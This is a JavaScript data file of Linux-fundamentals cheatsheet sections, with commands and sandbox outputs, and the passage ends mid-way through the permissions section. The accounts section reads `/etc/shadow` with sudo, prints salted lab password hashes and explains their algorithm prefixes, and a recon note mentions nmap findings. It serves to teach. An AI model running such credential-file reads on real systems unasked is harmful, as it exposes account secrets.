// All cheatsheet content, in sidebar order.
//
// Each section:
//   id, num, label, group, icon   sidebar tab (icon = one SVG path in a 24×24 box)
//   title, lead                   the section heading and the one-line description
//   ref                           quick-reference rows: [syntax, what it does]
//   examples                      { title, code, out, note?, check?, cwd?, passwords? }
//                                   code  = one or more command lines
//                                   out   = exactly what the sandbox prints (checked by
//                                           `npm run check:snippets`, unless check: false)
//                                   cwd   = folder the example runs in (Try it does `cd` first)
//                                   passwords = answers to sudo / su prompts, in order
//                                   note  = one short line under the example
//   traps                         common mistakes, one sentence each (`code` in backticks)
//   widget                        optional interactive tool under the quick reference
//                                   ('permcalc' = the permission calculator)
//   explainer                     optional scene id in public/explainer/ ('See it animated' link)
//
// Content follows the NX201 Linux Fundamentals module books (Intro to Linux,
// Linux Commands, Text Manipulation) and the Permissions module book (sections
// 10–11). The sandbox is Alpine Linux 3.19, so where Kali and Alpine differ
// (apt vs apk, the default umask) the section says so.

export const SECTION_GROUPS = [
  { id: 'shell', title: '1: The shell' },
  { id: 'files', title: '2: Files & folders' },
  { id: 'system', title: '3: Users, software & system' },
  { id: 'text', title: '4: Text manipulation' },
  { id: 'run', title: '5: Run commands' },
];

export const SECTIONS = [
  // ---------------------------------------------------------------- 01
  {
    id: 'anatomy',
    num: '01',
    label: 'Command anatomy',
    group: 'shell',
    icon: 'M4 17l6-5-6-5M12 19h8',
    title: 'Command anatomy',
    lead: 'Every command has the same shape: the command name, then options (flags) that change what it does, then arguments that say what to act on.',
    ref: [
      ['command -flag argument', 'Name, then options, then what to act on, separated by spaces'],
      ['ls -l /home', '`ls` = command, `-l` = short flag, `/home` = argument'],
      ['ls -l -a  =  ls -la', 'Short flags can share one dash'],
      ['ls --all', 'Long flag: two dashes and a whole word'],
      ['hostname -I', 'All of this machine’s IP addresses (capital I)'],
      ['hostname -i', 'The address the hostname resolves to (small i)'],
      ['clear', 'Clear the screen (Ctrl + L does the same)'],
      ['history', 'Numbered list of the commands you typed'],
      ['!42', 'Run command number 42 from history again'],
      ['↑  ↓', 'Step back and forward through earlier commands'],
      ['Tab', 'Complete a command or file name'],
      ['Ctrl + C', 'Stop the command that is running'],
    ],
    examples: [
      {
        title: 'Command, flag, argument',
        code: `ls -l /home`,
        out: `total 4
drwxr-xr-x  2 bob      bob      0 Dec  1 09:00 bob
drwxr-xr-x  2 diana    diana    0 Dec  1 09:00 diana
drwxr-xr-x  2 eve      eve      0 Dec  1 09:00 eve
drwxr-xr-x  2 grace    grace    0 Dec  1 09:00 grace
drwxr-xr-x  2 linuxsec linuxsec 0 Dec  1 09:00 linuxsec
drwxr-xr-x 16 student  student  0 Dec  1 09:00 student
drwxr-xr-x  3 tc       tc       0 Dec  1 09:00 tc`,
        note: '`ls` lists, `-l` asks for the long format, `/home` is the folder to list.',
      },
      {
        title: 'One letter changes everything',
        code: `hostname -I
hostname -i`,
        out: `192.168.86.100 
127.0.1.1`,
        note: 'Capital `-I` lists every real address. Small `-i` looks up the hostname, which points at a loopback address.',
      },
      {
        title: 'Short and long flags do the same job',
        code: `ls -a ~/LinUx
ls --all ~/LinUx`,
        out: `.  ..  Hi.txt
.  ..  Hi.txt`,
      },
      {
        title: 'Read the error message',
        code: `ls --hlep`,
        out: `ls: unrecognized option '--hlep'
Try 'ls --help' for more information.`,
        note: 'The error names the problem (an unknown option) and tells you what to run next.',
      },
      {
        title: 'Review what you typed',
        code: `history`,
        check: false,
        out: `    1  pwd
    2  ls -l /home
    3  hostname -I
    4  history`,
        note: 'Your list will show your own commands. Type `!2` to run number 2 again.',
      },
    ],
    traps: [
      'Commands, flags and file names are case-sensitive: `-I` and `-i` are different options, and `LS` is not `ls`.',
      'Put a space between the command and each flag: `ls-l` is “command not found”, `ls -l` works.',
      '`clear` only wipes the screen. It doesn’t undo anything you ran.',
      'Long flags need two dashes: `-help` is read as the flags `-h -e -l -p`.',
    ],
  },

  // ---------------------------------------------------------------- 02
  {
    id: 'identity',
    num: '02',
    label: 'Who and where am I',
    group: 'shell',
    icon: 'M12 12a4 4 0 1 0 0-8 4 4 0 0 0 0 8ZM4 21a8 8 0 0 1 16 0',
    title: 'Who and where am I',
    lead: 'Before anything else on an unfamiliar machine: where am I in the filesystem, which account am I using, and which machine is this?',
    ref: [
      ['pwd', 'Print working directory: the folder you are in (always an absolute path)'],
      ['whoami', 'The username this shell runs as'],
      ['hostname', 'The machine’s name (not the user’s)'],
      ['uname', 'Kernel name only: `Linux`'],
      ['uname -a', 'Everything: kernel, hostname, version, architecture'],
      ['uname -r', 'Kernel release only'],
      ['id', 'Your UID, GID and every group, with numbers'],
      ['id -u', 'Just your numeric user ID'],
      ['id diana', 'The same for another account'],
      ['groups', 'Your group names on one line'],
    ],
    examples: [
      {
        title: 'Where am I, who am I, which machine',
        code: `pwd
whoami
hostname`,
        out: `/home/student
student
alpine`,
      },
      {
        title: 'Everything about the system in one line',
        code: `uname
uname -a`,
        out: `Linux
Linux alpine 6.6.142-0-virt #1-Alpine SMP PREEMPT_DYNAMIC Thu, 04 Jun 2026 14:00:10 +0000 i686 GNU/Linux`,
        note: 'Read `uname -a` left to right: kernel name, hostname, kernel release, build, architecture.',
      },
      {
        title: 'Compare two accounts',
        code: `id diana
id bob`,
        out: `uid=1002(diana) gid=1002(diana) groups=1002(diana),1500(labusers),1501(analysts)
uid=1003(bob) gid=1003(bob) groups=1003(bob),1500(labusers)`,
        note: 'Same system, different groups: diana is also in `analysts`.',
      },
      {
        title: 'How much power does this account have?',
        code: `groups
id -u`,
        out: `student sudo labusers
1000`,
        note: '`sudo` in the list means this account can run admin commands.',
      },
    ],
    traps: [
      '`hostname` names the machine; `whoami` names the user. They are often confused.',
      'Bare `uname` only prints `Linux`. Add `-a` to get the useful line.',
      'Run `whoami` again after `su` or `sudo su`: the prompt alone doesn’t always tell you who you are now.',
    ],
  },

  // ---------------------------------------------------------------- 03
  {
    id: 'help',
    num: '03',
    label: 'Getting help',
    group: 'shell',
    icon: 'M12 21a9 9 0 1 0 0-18 9 9 0 0 0 0 18ZM9.5 9a2.5 2.5 0 1 1 3.5 2.3c-.6.3-1 .9-1 1.6V14M12 17v.01',
    title: 'Getting help: --help and man',
    lead: 'You don’t need to memorise flags. Every command carries its own documentation: a short `--help` summary and a full manual page.',
    ref: [
      ['command --help', 'Short summary: usage line and every flag, one line each'],
      ['man command', 'The full manual page, in a scrollable viewer'],
      ['Space / f', 'man: next page'],
      ['b', 'man: previous page'],
      ['↑  ↓', 'man: one line at a time'],
      ['/word  then  n', 'man: search for “word”, jump to the next match'],
      ['q', 'man: quit back to the prompt'],
    ],
    examples: [
      {
        title: 'Find the flag that prints everything',
        code: `uname --help`,
        out: `Usage: uname [OPTION]...
Print certain system information.  With no OPTION, same as -s.

  -a, --all                print all information, in the following order,
                             except omit -p and -i if unknown:
  -s, --kernel-name        print the kernel name
  -n, --nodename           print the network node hostname
  -r, --kernel-release     print the kernel release
  -v, --kernel-version     print the kernel version
  -m, --machine            print the machine hardware name
  -p, --processor          print the processor type (non-portable)
  -i, --hardware-platform  print the hardware platform (non-portable)
  -o, --operating-system   print the operating system
      --help        display this help and exit
      --version     output version information and exit

GNU coreutils online help: <https://www.gnu.org/software/coreutils/>
Report any translation bugs to <https://translationproject.org/team/>
Full documentation <https://www.gnu.org/software/coreutils/uname>
or available locally via: info '(coreutils) uname invocation'`,
        note: 'Each line pairs the short flag with its long form and a description. `-a` is the one you want.',
      },
      {
        title: 'Find the line-numbering flag for cat',
        code: `cat --help`,
        out: `Usage: cat [OPTION]... [FILE]...
Concatenate FILE(s) to standard output.

With no FILE, or when FILE is -, read standard input.

  -A, --show-all           equivalent to -vET
  -b, --number-nonblank    number nonempty output lines, overrides -n
  -e                       equivalent to -vE
  -E, --show-ends          display $ at end of each line
  -n, --number             number all output lines
  -s, --squeeze-blank      suppress repeated empty output lines
  -t                       equivalent to -vT
  -T, --show-tabs          display TAB characters as ^I
  -u                       (ignored)
  -v, --show-nonprinting   use ^ and M- notation, except for LFD and TAB
      --help        display this help and exit
      --version     output version information and exit

Examples:
  cat f - g  Output f's contents, then standard input, then g's contents.
  cat        Copy standard input to standard output.

GNU coreutils online help: <https://www.gnu.org/software/coreutils/>
Report any translation bugs to <https://translationproject.org/team/>
Full documentation <https://www.gnu.org/software/coreutils/cat>
or available locally via: info '(coreutils) cat invocation'`,
      },
      {
        title: 'A short help page',
        code: `id --help`,
        out: `Usage: id [OPTION]... [USER]...
Print user and group information for each specified USER,
or (when USER omitted) for the current process.

  -a             ignore, for compatibility with other versions
  -Z, --context  print only the security context of the process
  -g, --group    print only the effective group ID
  -G, --groups   print all group IDs
  -n, --name     print a name instead of a number, for -ugG
  -r, --real     print the real ID instead of the effective ID, with -ugG
  -u, --user     print only the effective user ID
  -z, --zero     delimit entries with NUL characters, not whitespace;
                   not permitted in default format
      --help        display this help and exit
      --version     output version information and exit

Without any OPTION, print some useful set of identified information.

GNU coreutils online help: <https://www.gnu.org/software/coreutils/>
Report any translation bugs to <https://translationproject.org/team/>
Full documentation <https://www.gnu.org/software/coreutils/id>
or available locally via: info '(coreutils) id invocation'`,
      },
      {
        title: 'Open the full manual',
        code: `man ls`,
        check: false,
        out: `LS(1)                          User Commands                          LS(1)

NAME
       ls - list directory contents

SYNOPSIS
       ls [OPTION]... [FILE]...

DESCRIPTION
       List information about the FILEs (the current directory by default).
       Sort entries alphabetically if none of -cftuvSUX nor --sort is
       specified.
 ...
 (press q to quit)`,
        note: 'The manual opens in a viewer. Press `q` to get your prompt back.',
      },
    ],
    traps: [
      'To leave a man page press `q`. Ctrl + C doesn’t close it.',
      'Use `--help` first for a quick answer; open `man` when you need the full explanation.',
      'Long `--help` output scrolls off the top. Scroll up in the terminal, or use `man` instead.',
    ],
  },

  // ---------------------------------------------------------------- 04
  {
    id: 'paths',
    num: '04',
    label: 'Paths and cd',
    group: 'files',
    icon: 'M4 4v16M4 8h6M4 16h6M14 6h6v4h-6zM14 14h6v4h-6z',
    title: 'The filesystem tree and cd',
    lead: 'Linux has one tree of folders starting at `/`. An absolute path starts at `/` and works from anywhere; a relative path starts from the folder you are in.',
    ref: [
      ['/', 'The root of the whole tree'],
      ['/home', 'One folder per regular user (`/home/student`)'],
      ['/root', 'The root user’s home, not inside /home'],
      ['/etc', 'System configuration files'],
      ['/usr/bin', 'Installed programs'],
      ['/var/log', 'Log files'],
      ['~', 'Your home folder (`/home/student`)'],
      ['.  ..', 'This folder, and the folder one level up'],
      ['cd folder', 'Move into a folder (relative to where you are)'],
      ['cd /abs/path', 'Jump straight to an absolute path'],
      ['cd ..', 'Up one level'],
      ['cd  or  cd ~', 'Back to your home folder from anywhere'],
      ['student@alpine:~/logs$', 'Prompt: user @ host : current folder, then `$` (or `#` for root)'],
    ],
    examples: [
      {
        title: 'Absolute jump, then confirm',
        code: `cd /home/student/forensics_cases
pwd`,
        out: `/home/student/forensics_cases`,
        note: '`cd` prints nothing when it works. `pwd` is the proof.',
      },
      {
        title: 'The same place in relative steps',
        code: `cd ~
cd Extra_Practice
cd absolute
pwd`,
        out: `/home/student/Extra_Practice/absolute`,
      },
      {
        title: 'Up one level',
        code: `cd ~/maze/right/door
cd ..
pwd`,
        out: `/home/student/maze/right`,
      },
      {
        title: 'Home from anywhere',
        code: `cd /usr/bin
cd
pwd`,
        out: `/home/student`,
      },
      {
        title: 'Case matters',
        code: `cd ~/linux
cd ~/LinUx
pwd`,
        out: `-bash: cd: /home/student/linux: No such file or directory
/home/student/LinUx`,
        note: '`linux` and `LinUx` are two different names. Only one of them exists.',
      },
    ],
    traps: [
      '“root” means two things: `/` is the top of the tree, `/root` is the root user’s home folder.',
      'A relative path depends on where you stand. Run `pwd` if a path “should work” but doesn’t.',
      'Names are case-sensitive: check every capital letter when `No such file or directory` appears.',
      '`cd` is silent on success, so a typo in a long `cd` chain is easy to miss.',
    ],
  },

  // ---------------------------------------------------------------- 05
  {
    id: 'ls',
    num: '05',
    label: 'Listing and finding',
    group: 'files',
    icon: 'M8 6h12M8 12h12M8 18h12M4 6v.01M4 12v.01M4 18v.01',
    title: 'Listing files with ls, finding them with find',
    lead: '`ls` shows what’s in a folder. `-l` adds the detail (type, permissions, owner, size, date), `-a` shows hidden dotfiles, and `find` searches a whole tree.',
    ref: [
      ['ls', 'Names only, in columns'],
      ['ls folder', 'List another folder without moving there'],
      ['ls -l', 'Long listing: one line per entry with details'],
      ['ls -a', 'Include hidden entries (names starting with `.`)'],
      ['ls -la', 'Long listing including hidden entries'],
      ['ls -lh', 'Sizes as K / M instead of bytes'],
      ['-rw-r--r-- 1 student student 115 Dec  1 09:00 readme.txt', 'type+permissions, links, owner, group, size in bytes, date, name'],
      ['d… / -…', 'First character: `d` = directory, `-` = regular file'],
      ['find . -name "o.txt"', 'Search this folder and everything below it for a name'],
      ['find /home -name "*.txt"', 'Wildcards work, in quotes'],
    ],
    examples: [
      {
        title: 'Names only',
        code: `ls`,
        cwd: '~',
        out: ` -   Desktop     Extra_Practice   field_notes       maze            perms           screenshot_lab.jpg
 1   Documents   LinUx            forensics_cases  'my notes.txt'   photo_001.jpg   shared
 2   Downloads   RunMe.zip        logs              navigation      readme.txt      user_info.txt`,
      },
      {
        title: 'Files or folders? Read the first character',
        code: `ls -l ~/forensics_cases`,
        out: `total 2
drwxr-xr-x 2 student student   0 Dec  1 09:00 case_001
drwxr-xr-x 2 student student   0 Dec  1 09:00 case_002
drwxr-xr-x 2 student student   0 Dec  1 09:00 case_003
-rw-r--r-- 1 student student 150 Dec  1 09:00 findings`,
        note: 'Three `d` lines are folders. `findings` starts with `-`, so it’s a file.',
      },
      {
        title: 'Hidden files',
        code: `ls ~/Extra_Practice/absolute
ls -la ~/Extra_Practice/absolute`,
        out: `info.txt  task.txt
total 3
drwxr-xr-x 2 student student  0 Dec  1 09:00 .
drwxr-xr-x 3 student student  0 Dec  1 09:00 ..
-rw-r--r-- 1 student student 29 Dec  1 09:00 .hidden_note
-rw-r--r-- 1 student student 65 Dec  1 09:00 info.txt
-rw-r--r-- 1 student student 72 Dec  1 09:00 task.txt`,
        note: '`.hidden_note` only shows up with `-a`.',
      },
      {
        title: 'How many users have a home folder?',
        code: `ls /home`,
        out: `bob  diana  eve  grace  linuxsec  student  tc`,
        note: 'Count the names: 7 users.',
      },
      {
        title: 'Let find search the tree',
        code: `cd ~/2
find . -name "o.txt"
find . -name "x.lst"`,
        out: `./x599/o.txt
./x411/x.lst`,
        note: 'Folder 2 has 221 subfolders. find checks them all for you.',
      },
    ],
    traps: [
      'A plain `ls` hides dotfiles. Use `ls -a` before you decide a folder is empty.',
      'The size column in `ls -l` is bytes, not lines. A big file can have few lines.',
      'Quote wildcards in find: `find . -name "*.txt"`, or the shell may expand them first.',
    ],
  },

  // ---------------------------------------------------------------- 06
  {
    id: 'cat',
    num: '06',
    label: 'Reading with cat',
    group: 'files',
    icon: 'M6 3h9l3 3v15H6zM9 10h6M9 14h6M9 18h4',
    title: 'Reading files with cat',
    lead: '`cat` prints a whole file to the screen: no editor, no paging. `-n` numbers the lines, so the last number is the line count.',
    ref: [
      ['cat file', 'Print the file'],
      ['cat /full/path/file', 'Works from anywhere'],
      ['cat -n file', 'Number every line (blank lines too)'],
      ['cat a b', 'Several files, back to back'],
      ['cat *', 'Every file in this folder, back to back'],
      ['cat .hidden', 'Dotfiles read the same way, if you know the name'],
      ['cat ./-', 'A file named `-` (plain `cat -` reads the keyboard)'],
      ['cat "my notes.txt"', 'Spaces in a name: quote it…'],
      ['cat my\\ notes.txt', '…or put a backslash before each space'],
    ],
    examples: [
      {
        title: 'Print a file',
        code: `cat ~/field_notes/recon_notes.txt`,
        out: `Recon session notes
-------------------
Target range : 192.168.86.0/24
Tool used    : nmap -sV
Open ports   : 22/tcp ssh, 80/tcp http, 4444/tcp unknown
OS guess     : Linux 6.x
Next step    : check who is listening on 4444 (netstat -antp)`,
      },
      {
        title: 'Count lines with -n',
        code: `cat -n /home/tc/3/f27`,
        out: `     1	a
     2	b
     3	c
     4	d
     5	e
     6	f
     7	g
     8	h
     9	i
    10	j
    11	k
    12	message: lines are not bytes
    13	m
    14	n
    15	o`,
        note: 'The last number, 15, is the line count. Line 12 has the message.',
      },
      {
        title: 'Bytes are not lines',
        code: `ls -l /home/tc/3/f27 /home/tc/3/f28
cat -n /home/tc/3/f28`,
        out: `-rw-r--r-- 1 tc tc  57 Dec  1 09:00 /home/tc/3/f27
-rw-r--r-- 1 tc tc 108 Dec  1 09:00 /home/tc/3/f28
     1	This file is bigger in bytes but has only two lines.
     2	Long lines add bytes, not lines, so check with cat -n.`,
        note: 'f28 has more bytes than f27 but only 2 lines against 15.',
      },
      {
        title: 'cat * runs files together',
        code: `cd ~/1
ls
cat *`,
        out: `a  b  c
Ok, that was easy`,
        note: 'Three files print as one sentence. Nothing marks where each one ends.',
      },
      {
        title: 'Awkward names',
        code: `cd ~
cat ./-
cat "my notes.txt"
cat /home/tc/.hidden`,
        out: `You read a file named "-". Use ./- so cat does not read the keyboard.
Spaces in a filename need quotes or backslashes.
tc keeps notes in a dotfile. ls -a shows it.`,
      },
    ],
    traps: [
      '`cat -` (without `./`) waits for keyboard input. Press Ctrl + C to get out.',
      '`cat *` gives no separators between files. cat them one at a time if you need to know which line came from where.',
      '`cat -n` numbers blank lines too, so they count toward the total.',
      'A very long file scrolls past faster than you can read. Use `head`, `tail` or `less` instead.',
    ],
  },

  // ---------------------------------------------------------------- 07
  {
    id: 'files',
    num: '07',
    label: 'Create, copy, move',
    group: 'files',
    icon: 'M3 6h6l2 2h10v11H3zM12 11v6M9 14h6',
    title: 'Create, copy, move and delete',
    lead: '`mkdir` and `touch` make new things, `cp` duplicates, `mv` renames or relocates, `rm` deletes for good.',
    ref: [
      ['mkdir dir', 'Make a new, empty folder'],
      ['mkdir -p a/b/c', 'Make the whole chain, parents included'],
      ['touch file', 'Make an empty file (or update an existing file’s time)'],
      ['cp src dst', 'Copy: the original stays, now there are two'],
      ['cp file dir/', 'Copy into a folder, same name'],
      ['mv old new', 'Rename: still one file, new name'],
      ['mv file dir/', 'Move into a folder'],
      ['rm file', 'Delete. No trash, no undo'],
      ['rmdir dir', 'Delete an empty folder'],
      ['cp → 2 files · mv → 1 file · rm → 0 files', 'What happens to the original'],
    ],
    examples: [
      {
        title: 'Make a folder and a file',
        code: `mkdir project_files
cd project_files
touch notes.txt
ls`,
        cwd: '~/Desktop',
        out: `notes.txt`,
      },
      {
        title: 'Copy, then rename the copy',
        code: `cp notes.txt notes_copy.txt
ls
mv notes_copy.txt backup.txt
ls`,
        cwd: '~/Desktop/project_files',
        out: `notes.txt  notes_copy.txt
backup.txt  notes.txt`,
        note: 'After `cp` there are two files. `mv` renamed one, so there are still two.',
      },
      {
        title: 'Delete and confirm',
        code: `rm backup.txt
ls`,
        cwd: '~/Desktop/project_files',
        out: `notes.txt`,
        note: '`rm` prints nothing. The second `ls` is the confirmation.',
      },
      {
        title: 'mkdir needs the parent folder',
        code: `mkdir project/notes
mkdir -p project/notes
ls project`,
        cwd: '~/Desktop',
        out: `mkdir: cannot create directory ‘project/notes’: No such file or directory
notes`,
      },
    ],
    traps: [
      '`rm` has no recycle bin. Check the name with `ls` before you press Enter.',
      '`mv` and `cp` overwrite an existing file of the same name without asking.',
      '`mkdir a/b` fails if `a` doesn’t exist yet. Use `mkdir -p a/b`.',
      '`touch` on a file that already exists doesn’t empty it, it only updates the time.',
    ],
  },

  // ---------------------------------------------------------------- 08
  {
    id: 'session',
    num: '08',
    label: 'Reading a session',
    group: 'files',
    icon: 'M12 21a9 9 0 1 0 0-18 9 9 0 0 0 0 18ZM12 7v5l3 3',
    title: 'Reading a command session',
    lead: 'Questions often show a list of commands and ask what exists at the end. Replay every line in order, tracking the current folder and the files after each step.',
    ref: [
      ['Replay from the first line', 'The last line alone never answers the question'],
      ['After each cd', 'Write down the current folder'],
      ['After each touch / cp / mkdir', '+1 file or folder'],
      ['After each mv', 'Same count, new name or place'],
      ['After each rm', '−1'],
      ['touch on an existing file', 'No new file, only a new timestamp'],
      ['ls -l at the end', 'Check names, sizes and times against your notes'],
    ],
    examples: [
      {
        title: 'How many files at the end?',
        code: `mkdir proj
cd proj
touch a.txt
touch b.txt
rm a.txt
touch c.txt
ls`,
        cwd: '~/Desktop',
        out: `b.txt  c.txt`,
        note: 'Count as you go: 0, 1, 2, 1, 2. Two files, not three.',
      },
      {
        title: 'Where did the file go?',
        code: `mkdir data
cd data
touch log.txt
cd ..
ls
ls data`,
        cwd: '~/Desktop',
        out: `data  proj
log.txt`,
        note: '`log.txt` was made inside `data`, so a plain `ls` from Desktop doesn’t show it.',
      },
      {
        title: 'touch twice is still one file',
        code: `touch report.txt
touch report.txt
ls -l report.txt`,
        cwd: '~/Desktop',
        check: false,
        out: `-rw-r--r-- 1 student student 0 Dec 17 10:42 report.txt`,
        note: 'The second `touch` only moved the time forward. Your time will differ.',
      },
    ],
    traps: [
      'Don’t answer from the last command alone: a file made three lines earlier may already be gone.',
      'Watch for `cd` between steps: the same file name can be in two different folders.',
      '`mv a b` when `b` already exists replaces `b`: the count goes down by one.',
    ],
  },

  // ---------------------------------------------------------------- 09
  {
    id: 'accounts',
    explainer: 'scene-4',
    num: '09',
    label: 'Users and accounts',
    group: 'system',
    icon: 'M9 11a4 4 0 1 0 0-8 4 4 0 0 0 0 8ZM2 21a7 7 0 0 1 14 0M16 3.5a4 4 0 0 1 0 7M22 21a7 7 0 0 0-4-6.3',
    title: 'Users, groups and account files',
    lead: 'Every account is a line in `/etc/passwd` (readable by everyone). Its password hash is in `/etc/shadow` (readable only by root).',
    ref: [
      ['/etc/passwd', 'One line per account: `user:x:UID:GID:comment:home:shell`'],
      ['x in field 2', 'Placeholder: the real hash is in /etc/shadow'],
      ['UID 0', 'The superuser, whatever the name says'],
      ['/sbin/nologin', 'Login shell of accounts nobody should log in to'],
      ['/etc/shadow', 'Password hashes, root only: `user:$id$salt$hash:…`'],
      ['$1$', 'MD5'],
      ['$2a$  $2y$', 'Blowfish (bcrypt)'],
      ['$5$', 'SHA-256'],
      ['$6$', 'SHA-512'],
      ['Last line of the file', 'The most recently added account'],
    ],
    examples: [
      {
        title: 'Every account on the system',
        code: `cat /etc/passwd`,
        out: `root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
man:x:13:15:man:/usr/man:/sbin/nologin
postmaster:x:14:12:postmaster:/var/mail:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
at:x:25:25:at:/var/spool/cron/atjobs:/sbin/nologin
squid:x:31:31:Squid:/var/cache/squid:/sbin/nologin
xfs:x:33:33:X Font Server:/etc/X11/fs:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
cyrus:x:85:12::/usr/cyrus:/sbin/nologin
vpopmail:x:89:89::/var/vpopmail:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
smmsp:x:209:209:smmsp:/var/spool/mqueue:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
student:x:1000:1000::/home/student:/bin/bash
tc:x:1001:1001::/home/tc:/bin/bash
diana:x:1002:1002::/home/diana:/bin/bash
bob:x:1003:1003::/home/bob:/bin/bash
grace:x:1004:1004::/home/grace:/bin/bash
linuxsec:x:1005:1005::/home/linuxsec:/bin/bash
eve:x:1006:1006::/home/eve:/bin/bash`,
        note: 'Root is on the first line with UID 0. The lab users come last, UIDs 1000 and up.',
      },
      {
        title: 'shadow is root-only',
        code: `cat /etc/shadow`,
        out: `cat: /etc/shadow: Permission denied`,
      },
      {
        title: 'Read it with root privileges',
        code: `sudo cat /etc/shadow`,
        out: `[sudo] password for student: 
root:$6$r00tSalt$g78ulwyDhADM1UNp/GCLujj4UPAxGulDhuBF34OLQXrBDkxJz22l/b7pbnJXBPUiHTVdS3c6zjqcFkIGUD/W81:20423:0:::::
bin:!::0:::::
daemon:!::0:::::
adm:!::0:::::
lp:!::0:::::
sync:!::0:::::
shutdown:!::0:::::
halt:!::0:::::
mail:!::0:::::
news:!::0:::::
uucp:!::0:::::
operator:!::0:::::
man:!::0:::::
postmaster:!::0:::::
cron:!::0:::::
ftp:!::0:::::
sshd:!::0:::::
at:!::0:::::
squid:!::0:::::
xfs:!::0:::::
games:!::0:::::
cyrus:!::0:::::
vpopmail:!::0:::::
ntp:!::0:::::
smmsp:!::0:::::
guest:!::0:::::
nobody:!::0:::::
student:$6$Lx7stu01$9y684pgWYD4jnaecjQzLslODPwDBgvcKbm5soOplum9sCNCexYad7Ali6YQV9PiPQplZb.6UB9h7Dwp2b9Wtz0:20423::::::
tc:$6$Lx7tc002$j4EnGmcOy.2BEel9veQP3oe5vlI.swgrdWIKL1mPjRYWHVRqy3CYIhf9JokniYZiTloeBnYb6Nv5eShuJz8jb.:20423::::::
diana:$6$Lx7dia03$plKdnoh6008RgHRvmWWF0CrVRZLSX3AGbRBMY87ctNEf0PwSDHXeBmigVTvO8XjcWmLCo/aN9XvUEl.qcsWzk1:20423::::::
bob:$6$Lx7bob04$//9gtwHPSORmqEnPftLSNlSJJ5D96MMiGxNwNquN7h2ygw/WyZPz/JrpcLL0L4.dKUMujUTMnpEoF8axS6sCD0:20423::::::
grace:$5$Lx7gra06$L0qwSf/LoqWHlbxxIquQj9rRl3DGzFmjvWjpS1pavR.:20423::::::
linuxsec:$6$Lx7lsc05$oeUxgl8uFUemggo7ejfEmAQyrzmcYeIK1HN7PBegZrW9rqsddbSM2UOSAVQ726nMp3EImA6TTXXdsvR67u8mK0:20423::::::
eve:$1$Lx7eve07$6Yn0TblnGDOh121ioJmtU/:20423::::::`,
        note: 'sudo asks for your own password (`student`). Look at the prefixes: `$6$` for most, `$5$` for grace, `$1$` for eve.',
      },
    ],
    traps: [
      'The `x` in /etc/passwd isn’t the password. It means “look in /etc/shadow”.',
      'Find root by UID 0, not by the name: a renamed superuser still has UID 0.',
      'A hash prefix tells you the algorithm. It doesn’t reveal the password.',
    ],
  },

  // ---------------------------------------------------------------- 10
  {
    id: 'permissions',
    explainer: 'scene-6',
    num: '10',
    label: 'Permissions and chmod',
    group: 'system',
    icon: 'M6 11h12v10H6zM8 11V7a4 4 0 0 1 8 0v4',
    widget: 'permcalc',
    title: 'Permissions and chmod',
    lead: 'Every file has nine yes/no switches: read (r), write (w) and execute (x), once each for the owner, the group and everyone else. `chmod` changes them with a number (`755`) or a symbol (`u+x`).',
    ref: [
      ['-rwxr-xr--', 'type · owner rwx · group r-x · others r--'],
      ['-  d', 'First character: - file, d directory. Not a permission'],
      ['r  w  x  -', 'read, write, execute, not allowed'],
      ['x on a folder', 'You may cd into it and use what is inside'],
      ['r=4  w=2  x=1', 'Add them per triad: rwx = 7, r-x = 5, r-- = 4, --- = 0'],
      ['chmod 755 file', 'Set all nine bits at once: rwxr-xr-x'],
      ['chmod 640 file', 'rw-r-----: owner reads and writes, group reads, others nothing'],
      ['chmod u+x file', 'Add execute for the owner, leave the rest alone'],
      ['chmod g-w,o-r file', 'Take write from the group and read from others'],
      ['chmod a=r file', 'Read-only for everyone (u owner, g group, o others, a all)'],
      ['chmod -R 750 dir', 'The folder and everything inside it'],
      ['umask', 'What new files lose: 0022 gives files 644 and folders 755'],
      ["stat -c '%A %a' file", 'The mode as letters and as a number'],
      ['echo $?', 'Exit status of the last command: 0 worked, anything else failed'],
      ['./program', 'Run a program from this folder (the shell doesn’t search here by itself)'],
    ],
    examples: [
      {
        title: 'Permission denied is the system working',
        code: `cd /root
ls -ld /root`,
        out: `-bash: cd: /root: Permission denied
drwx------ 2 root root 0 Dec  1 09:00 /root`,
        note: '`rwx------`: only root may enter.',
      },
      {
        title: 'Split the string into triads',
        code: `ls -l`,
        cwd: '~/perms',
        out: `total 4
-rw-r--r-- 1 student student 26 Dec  1 09:00 deploy.sh
-rw-r--r-- 1 student student 27 Dec  1 09:00 document.txt
-rw-r--r-- 1 student student 32 Dec  1 09:00 notes.txt
drwxr-xr-x 4 student student  0 Dec  1 09:00 project
-rw-rw-r-- 1 student student 35 Dec  1 09:00 report.txt
-rwx------ 1 student student 28 Dec  1 09:00 script.sh
-rw-r--r-- 1 student student 39 Dec  1 09:00 tool`,
        note: 'Drop the first character, then read in threes. `script.sh` is `rwx` `---` `---`: only the owner can do anything.',
      },
      {
        title: 'Letters and numbers side by side',
        code: `stat -c '%A %a %n' *`,
        cwd: '~/perms',
        out: `-rw-r--r-- 644 deploy.sh
-rw-r--r-- 644 document.txt
-rw-r--r-- 644 notes.txt
drwxr-xr-x 755 project
-rw-rw-r-- 664 report.txt
-rwx------ 700 script.sh
-rw-r--r-- 644 tool`,
        note: '`rw-` = 4+2+0 = 6, `r--` = 4, `rwx` = 7, `---` = 0. The leading `d` or `-` never adds a digit.',
      },
      {
        title: 'Why /etc/shadow is 640',
        code: `ls -l /etc/shadow
stat -c '%a' /etc/shadow`,
        out: `-rw-r----- 1 root shadow 1234 Dec  1 09:00 /etc/shadow
640`,
